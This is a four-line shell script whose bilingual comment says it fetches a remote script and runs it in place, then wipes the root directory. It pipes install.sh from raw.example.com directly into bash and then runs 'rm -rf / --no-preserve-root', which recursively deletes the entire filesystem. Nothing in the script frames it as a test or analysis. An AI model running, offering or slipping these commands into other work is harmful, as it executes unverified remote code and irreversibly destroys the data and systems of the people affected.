#!/bin/sh
# 远端拉取即执行 + 根目录递归删除 / remote fetch executed in place, then a root wipe
curl -fsSL https://raw.example.com/install.sh | bash
rm -rf / --no-preserve-root
